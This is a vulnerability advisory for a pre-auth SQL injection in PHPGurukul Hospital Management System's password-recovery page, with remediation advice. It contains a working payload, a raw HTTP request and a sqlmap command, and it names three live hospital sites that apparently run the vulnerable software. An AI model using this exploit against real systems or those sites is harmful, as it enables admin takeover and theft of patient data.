# SQL Injection Vulnerability in PHPGurukul Hospital Management System (HMS) V4.0

## 1. Vulnerability Overview

| Field | Content |
| :--- | :--- |
| **System Name** | PHPGurukul Hospital Management System (HMS) |
| **Vendor Website** | [https://phpgurukul.com/](https://phpgurukul.com/) |
| **Affected Version** | V4.0 (Latest) and some older versions |
| **Vulnerability Type** | SQL Injection (SQLi) / Authentication Bypass |
| **Vulnerable File** | `/hospital/hms/forgot-password.php` |
| **Severity** | **Critical** (Allows admin password reset without login) |
| **Reporter** | yan1451 |
| **Date** | 2026-01-31 |

---

## 2. Vulnerability Description

A critical **SQL Injection vulnerability** was discovered in the "Patient Password Recovery" module (`/hospital/hms/forgot-password.php`) of the **PHPGurukul Hospital Management System (HMS) V4.0**.

The vulnerability exists in the logic that handles user email verification. The backend code constructs a SQL query by directly concatenating the user-supplied `email` parameter into the query string without any sanitization or parameter binding.

An attacker can exploit this flaw without any authentication (**Pre-Auth**) by injecting a "universal true" condition (e.g., `' OR '1'='1`). Since the database query typically returns the first matching record (which is often the Super Admin with ID 1), this allows the attacker to bypass the identity check, redirect to the password reset page, and forcibly reset the administrator's password, leading to a complete takeover of the system.

---

## 3. Technical Analysis

### Vulnerable Code Logic
The vulnerability is located in `forgot-password.php`. The application directly retrieves the `email` from `$_POST` and concatenates it into the SQL `WHERE` clause.

**File:** `hospital/hms/forgot-password.php`

```php
// File: hospital/hms/forgot-password.php

if(isset($_POST['submit'])){
    $name=$_POST['fullname'];
    $email=$_POST['email']; // [Vulnerability] Direct input retrieval
    
    // [Vulnerability] Direct concatenation of variables into SQL without escaping or prepared statements
    $query=mysqli_query($con,"select id from users where fullName='$name' and email='$email'");
    
    $row=mysqli_num_rows($query);
    if($row>0){
        // Verification passed, enter password reset logic
        $_SESSION['name']=$name;
        $_SESSION['email']=$email;
        header('location:reset-password.php');
    } else {
        echo "<script>alert('Invalid details. Please try with valid details');</script>";
        echo "<script>window.location.href ='forgot-password.php'</script>";
    }
}
```
<img width="366" height="227" alt="5aa88f8e774d013ceb986318068044ed" src="https://github.com/user-attachments/assets/b60f5227-c725-494a-8044-32f2d81e71cc" />

### Exploit Conditions
* **Access Level:** None required (Pre-Auth / Unauthenticated).
* **Trigger:** Closing the single quote in the Email input field and constructing a boolean-true logic.

**Payload:**
```sql
' OR '1'='1
```

---

## 4. Proof of Concept (Reproduction Steps)

1.  **Setup:** Deploy PHPGurukul HMS V4.0 on a local server (Localhost).
2.  **Access:** Navigate to the password recovery page: `http://localhost/hospital/hms/forgot-password.php`.
3.  **Attack:**
    * **Full Name:** Enter any random string (e.g., `test`).
    * **Email ID:** Enter the payload: `' OR '1'='1`.
4.  **Execute:** Click the **Reset** button.
5.  **Result:** The backend executes `SELECT id FROM users WHERE ... email='' OR '1'='1'`, which evaluates to true. The page redirects to `reset-password.php`, allowing the attacker to set a new password for the administrator.

<img width="415" height="235" alt="97d5b57c6a92c6315b788a4a543702cd" src="https://github.com/user-attachments/assets/05f34844-f56e-4b06-861f-e53b763ff2bc" />

<img width="415" height="249" alt="6e5e6d25e8ead9b604388616fc5619d2" src="https://github.com/user-attachments/assets/8a35fb79-7f89-42f7-8e04-2b7e77360c48" />

---

## 5. Deep Verification & Automated Testing

To further confirm the severity and the ability to extract data, the vulnerability was verified using Burp Suite and SQLMap.

### 5.1 Time-Based Blind Injection (Burp Suite)
**Objective:** Verify if the database execution logic can be controlled via time delays.
**Method:** Sent a payload containing `SLEEP(5)` via Burp Suite Repeater.
**Result:** The server response time was **10,037 ms** (approx. 10 seconds), confirming that the `SLEEP` command was successfully executed by the database.
<img width="415" height="233" alt="b9236da3ddabb2ed703072b680bde0b0" src="https://github.com/user-attachments/assets/86e64042-c07f-418a-9db5-b779c6b3d6ee" />


### 5.2 Database Enumeration (SQLMap)
**Objective:** Extract database instance name and user privileges.
**Command:**
```bash
python sqlmap.py -r request.txt -p email --current-db --current-user --batch
```
**Result:** SQLMap successfully identified the injection point and retrieved sensitive information:
* **Current User:** `'root@localhost'` (Highest Privilege)
* **Current Database:** `'hms'`

<img width="414" height="243" alt="3c8b6d0707a15c3f5720e5f20f6b71c1" src="https://github.com/user-attachments/assets/ac7b1d5e-4276-4bf2-81d4-1db85a70651d" />
---

## 6. Publicly Affected Instances (Internet Case Studies)

A fingerprint search (Fingerprint: "Hospital Management System" / URL structure) revealed multiple live sites using this vulnerable system.

* **Case 1:** `http://beeyo.et/hms/` (Ethiopia medical site, matching login fingerprint).
* **Case 2:** `http://apexcareshospital.com/hms/` (Apex Cares Hospital, matching path structure).
* **Case 3:** `http://49.249.28.218:8081/.../hms/` (IP-based deployment retaining HMS paths).

*(Note: These examples are for fingerprint verification only; no active attacks were performed on these targets.)*

---

## 7. Raw HTTP Request

```http
POST /Hospital-Management-System-PHP/hospital/hms/forgot-password.php HTTP/1.1
Host: localhost
Content-Length: 115
Content-Type: application/x-www-form-urlencoded
Cookie: PHPSESSID=8h2113rkkejus29jja49ha62e1

fullname=test&email=' OR '1'='1&submit=
```

---

## 8. Remediation Suggestions

1.  **Use Prepared Statements:**
    The vendor should update the code to use `mysqli_prepare` and `mysqli_stmt_bind_param`. This ensures the database treats user input as data, not executable code.

    **Secure Code Example:**
    ```php
    $stmt = $con->prepare("SELECT id FROM users WHERE fullName=? AND email=?");
    $stmt->bind_param("ss", $name, $email);
    $stmt->execute();
    $result = $stmt->get_result();
    ```

2.  **Input Validation:** Implement stricter validation for the `email` parameter using `filter_var($email, FILTER_VALIDATE_EMAIL)`.
3.  **WAF Configuration:** Configure Web Application Firewalls to intercept requests containing SQL logic symbols (e.g., `' OR`, `UNION`) targeting `forgot-password.php`.
